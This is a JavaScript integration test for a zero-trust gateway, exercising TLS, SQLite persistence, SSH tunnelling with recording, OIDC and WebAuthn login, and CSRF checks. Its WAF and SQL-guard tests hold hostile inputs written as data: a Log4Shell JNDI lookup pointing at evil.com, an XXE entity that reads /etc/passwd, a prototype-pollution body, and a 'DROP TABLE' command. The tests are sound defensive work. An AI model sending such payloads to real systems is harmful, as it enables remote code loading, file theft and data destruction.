import test from 'node:test';
import assert from 'node:assert/strict';
import crypto from 'node:crypto';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import net from 'node:net';
import https from 'node:https';
import { createZeroTrustGateway } from '../src/gateway/server.js';
import { SovereignIdentityAuthority } from '../src/crypto/ca.js';

function httpsGetJson(url, headers = {}) {
  return new Promise((resolve, reject) => {
    const req = https.request(url, { method: 'GET', headers, rejectUnauthorized: false }, (res) => {
      const chunks = [];
      res.on('data', (c) => chunks.push(c));
      res.on('end', () => {
        resolve({ status: res.statusCode, body: JSON.parse(Buffer.concat(chunks).toString('utf8')) });
      });
    });
    req.on('error', reject);
    req.end();
  });
}

test('Enterprise Upgrades: SQLite Persistence, HTTPS/TLS, TCP/SSH Recording, OIDC SSO, OWASP WAF & UEBA', async (t) => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'sovereign-zt-'));
  const dbPath = path.join(tmpDir, 'sovereign.db');
  const caKeyPath = path.join(tmpDir, 'ca-key.enc.json');
  const certDir = path.join(tmpDir, 'certs');
  const adminKey = 'enterprise-test-admin-key';

  // 1. Start Gateway #1 with SQLite persistence + Encrypted CA Key + Real HTTPS/TLS 1.3
  const gw1 = createZeroTrustGateway({
    dbPath,
    caKeyPath,
    auditLogPath: null,
    adminApiKey: adminKey,
    tls: true,
    tlsCertDir: certDir,
  });

  const keys = SovereignIdentityAuthority.generateClientKeyPair();
  gw1.ca.registerIdentity({
    id: 'persisted-op',
    name: 'Persisted Officer',
    role: 'operator',
    publicKeyPem: keys.publicKeyPem,
  });
  // Mint a session on Gateway #1 before restart
  const chBefore = gw1.ca.createChallenge('persisted-op');
  const sigBefore = crypto
    .sign(null, Buffer.from(chBefore.nonce, 'utf8'), crypto.createPrivateKey(keys.privateKeyPem))
    .toString('base64');
  const sessBefore = gw1.ca.verifyChallengeAndIssueSession({
    identityId: 'persisted-op',
    nonce: chBefore.nonce,
    signatureBase64: sigBefore,
    clientIp: '127.0.0.1',
    deviceFingerprint: 'dev-persist',
  });
  assert.equal(sessBefore.ok, true);

  gw1.policy.requestJitAccess({
    identityId: 'persisted-op',
    role: 'operator',
    serviceId: 'legacy-border-db',
    durationMinutes: 20,
    justification: 'Border audit',
  });

  await new Promise((resolve) => gw1.server.listen(0, '127.0.0.1', resolve));
  const httpsPort = gw1.server.address().port;

  // Verify real HTTPS/TLS works with generated pure-Node X.509 certificate
  const tlsResp = await httpsGetJson(`https://127.0.0.1:${httpsPort}/api/overview`, { 'X-Admin-Key': adminKey });
  assert.equal(tlsResp.status, 200);
  assert.equal(tlsResp.body.ok, true);
  assert.equal(tlsResp.body.auditIntegrity.valid, true);

  // Close Gateway #1 and boot Gateway #2 on same SQLite DB + Encrypted CA key -> session survives restart!
  gw1.server.close();
  gw1.store.close();

  const gw2 = createZeroTrustGateway({
    dbPath,
    caKeyPath,
    auditLogPath: null,
    adminApiKey: adminKey,
    tls: false,
  });
  assert.equal(gw2.ca.identities.has('persisted-op'), true);
  assert.equal(gw2.policy.listJitRequests().length, 1);
  assert.equal(
    gw2.ca.verifySessionToken(sessBefore.token, { clientIp: '127.0.0.1', deviceFingerprint: 'dev-persist' }).ok,
    true
  );

  await new Promise((resolve) => gw2.server.listen(0, '127.0.0.1', resolve));
  const baseUrl = `http://127.0.0.1:${gw2.server.address().port}`;

  // 2. Non-HTTP TCP/SSH Proxy + Session Recording
  const mockSshServer = net.createServer((sock) => {
    sock.on('error', () => {});
    sock.write('SSH-2.0-SovereignMock\n');
    sock.on('data', (d) => sock.write(`ECHO:${d.toString('utf8')}`));
  });
  await new Promise((resolve) => mockSshServer.listen(0, '127.0.0.1', resolve));
  const sshPort = mockSshServer.address().port;

  t.after(() => {
    gw2.tcpProxy.closeAll();
    gw2.server.close();
    gw2.store.close();
    mockSshServer.close();
    fs.rmSync(tmpDir, { recursive: true, force: true });
  });

  const tunRes = await fetch(`${baseUrl}/api/tcp/tunnel`, {
    method: 'POST',
    headers: { 'X-Admin-Key': adminKey, 'Content-Type': 'application/json' },
    body: JSON.stringify({
      identityId: 'persisted-op',
      serviceId: 'ssh-border-bastion',
      protocol: 'ssh',
      targetHost: '127.0.0.1',
      targetPort: sshPort,
    }),
  });
  assert.equal(tunRes.status, 201);
  const { tunnel } = await tunRes.json();

  // Connect through the Zero-Trust TCP tunnel and exchange commands
  const received = await new Promise((resolve, reject) => {
    const client = net.createConnection({ host: tunnel.localHost, port: tunnel.localPort }, () => {
      client.write('show status\n');
    });
    let data = '';
    client.on('data', (chunk) => {
      data += chunk.toString('utf8');
      if (data.includes('ECHO:show status')) {
        client.end();
        resolve(data);
      }
    });
    client.on('error', reject);
  });
  assert.match(received, /SSH-2\.0-SovereignMock/);
  assert.match(received, /ECHO:show status/);

  // Verify TCP Session Recording persisted in SQLite
  const recsRes = await fetch(`${baseUrl}/api/tcp/recordings`, { headers: { 'X-Admin-Key': adminKey } });
  const { recordings } = await recsRes.json();
  assert.ok(recordings.length >= 1);
  assert.match(recordings[0].transcript, /show status/);

  // 3. Enterprise OIDC / SSO Federation (AD Group -> Role mapping)
  const idToken = gw2.oidc.signTestIdToken({
    sub: 'ad-user-42',
    name: 'Amine Inspector',
    groups: ['CN=Border-Operators'],
  });
  const ssoRes = await fetch(`${baseUrl}/auth/oidc/exchange`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json', 'X-Device-Fingerprint': 'ad-laptop-42' },
    body: JSON.stringify({ idToken }),
  });
  assert.equal(ssoRes.status, 200);
  const ssoBody = await ssoRes.json();
  assert.equal(ssoBody.session.identityId, 'sso:ad-user-42');
  assert.equal(ssoBody.session.role, 'operator');

  // 4. Extended OWASP CRS WAF (Log4Shell JNDI, XXE, Prototype Pollution, Scanner UA)
  assert.equal(gw2.waf.inspectRequest({ url: '/svc/portal?x=${jndi:ldap://evil.com/a}' }).category, 'LOG4SHELL_JNDI');
  assert.equal(gw2.waf.inspectRequest({ url: '/svc/portal', body: '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>' }).category, 'XXE_INJECTION');
  assert.equal(gw2.waf.inspectRequest({ url: '/svc/portal', body: '{"__proto__":{"admin":true}}' }).category, 'PROTOTYPE_POLLUTION');
  assert.equal(gw2.waf.inspectRequest({ url: '/svc/portal', headers: { 'user-agent': 'sqlmap/1.7' } }).category, 'AUTOMATED_SCANNER');

  // 5. Behavioral UEBA: Off-hours critical service access raises alert
  const uebaRes = gw2.anomaly.observeBehavior({
    identityId: 'sso:ad-user-42',
    sessionId: ssoBody.session.sessionId,
    serviceId: 'legacy-border-db',
    tier: 'critical',
    hourOverride: 3, // 03:00 UTC (outside 06:00-22:00 baseline)
  });
  assert.equal(uebaRes.anomalous, true);
  assert.equal(uebaRes.signals[0].signalType, 'UEBA_OFF_HOURS_CRITICAL_ACCESS');

  // 6. Full WebAuthn Assertion Verification (/auth/webauthn/options -> /auth/webauthn/verify)
  const waOpts = await (
    await fetch(`${baseUrl}/auth/webauthn/options`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ identityId: 'persisted-op' }),
    })
  ).json();
  const clientDataBuf = Buffer.from(
    JSON.stringify({ type: 'webauthn.get', challenge: waOpts.challenge, origin: 'https://localhost' })
  );
  const authDataBuf = crypto.randomBytes(37);
  const clientHash = crypto.createHash('sha256').update(clientDataBuf).digest();
  const waSig = crypto.sign(null, Buffer.concat([authDataBuf, clientHash]), crypto.createPrivateKey(keys.privateKeyPem));
  const waVerRes = await fetch(`${baseUrl}/auth/webauthn/verify`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json', 'X-Device-Fingerprint': 'yubikey-5' },
    body: JSON.stringify({
      identityId: 'persisted-op',
      clientDataJSONBase64: clientDataBuf.toString('base64url'),
      authenticatorDataBase64: authDataBuf.toString('base64url'),
      signatureBase64: waSig.toString('base64url'),
      expectedOrigin: 'https://localhost',
    }),
  });
  assert.equal(waVerRes.status, 200);
  assert.ok((await waVerRes.json()).token);

  // 7. OIDC RS256 / JWKS Asymmetric Federation (Keycloak / Entra ID style)
  const idpRsa = crypto.generateKeyPairSync('rsa', { modulusLength: 2048 });
  const idpJwk = { ...idpRsa.publicKey.export({ format: 'jwk' }), kid: 'keycloak-kid-1', alg: 'RS256' };
  gw2.oidc.registerJwk(idpJwk);
  const rs256Token = gw2.oidc.signTestRs256IdToken(
    { sub: 'entra-admin-9', name: 'Entra Admin', groups: ['CN=ZT-Admins'] },
    idpRsa.privateKey,
    'keycloak-kid-1'
  );
  const rs256Res = await fetch(`${baseUrl}/auth/oidc/exchange`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json', 'X-Device-Fingerprint': 'corp-device-9' },
    body: JSON.stringify({ idToken: rs256Token }),
  });
  assert.equal(rs256Res.status, 200);
  assert.equal((await rs256Res.json()).session.role, 'admin');

  // 8. Protocol-Aware Database SQL Guard blocks destructive DROP TABLE inside postgres tunnel
  const pgTunRes = await fetch(`${baseUrl}/api/tcp/tunnel`, {
    method: 'POST',
    headers: { 'X-Admin-Key': adminKey, 'Content-Type': 'application/json' },
    body: JSON.stringify({
      identityId: 'persisted-op',
      serviceId: 'pg-civil-db',
      protocol: 'postgres',
      targetHost: '127.0.0.1',
      targetPort: sshPort,
    }),
  });
  const { tunnel: pgTun } = await pgTunRes.json();
  const pgResp = await new Promise((resolve, reject) => {
    const c = net.createConnection({ host: pgTun.localHost, port: pgTun.localPort }, () => {
      c.write('DROP TABLE citizens;\n');
    });
    let out = '';
    c.on('data', (d) => {
      out += d.toString('utf8');
      if (out.includes('SOVEREIGN_SQL_GUARD_BLOCKED')) resolve(out);
    });
    c.on('error', reject);
  });
  assert.match(pgResp, /SQL-GUARD-DROP/);

  // 9. Hardened Admin Login (HttpOnly Cookie + CSRF) + Dynamic Service Registration in SQLite
  const loginRes = await fetch(`${baseUrl}/api/admin/login`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ adminKey }),
  });
  assert.equal(loginRes.status, 200);
  const setCookie = loginRes.headers.get('set-cookie') || '';
  assert.match(setCookie, /HttpOnly/);
  assert.match(setCookie, /SameSite=Strict/);
  const cookieHeader = setCookie.split(';')[0];
  const { csrfToken } = await loginRes.json();

  // Mutating request without CSRF token must fail (401)
  const noCsrfRes = await fetch(`${baseUrl}/api/services`, {
    method: 'POST',
    headers: { Cookie: cookieHeader, 'Content-Type': 'application/json' },
    body: JSON.stringify({ id: 'dyn-hr', prefix: '/svc/hr', target: 'http://127.0.0.1:9001' }),
  });
  assert.equal(noCsrfRes.status, 401);

  // With valid Cookie + CSRF token -> succeeds & persists in SQLite
  const withCsrfRes = await fetch(`${baseUrl}/api/services`, {
    method: 'POST',
    headers: { Cookie: cookieHeader, 'X-CSRF-Token': csrfToken, 'Content-Type': 'application/json' },
    body: JSON.stringify({ id: 'dyn-hr', prefix: '/svc/hr', target: 'http://127.0.0.1:9001' }),
  });
  assert.equal(withCsrfRes.status, 201);
  assert.ok(gw2.store.loadServices().some((s) => s.id === 'dyn-hr'));
});
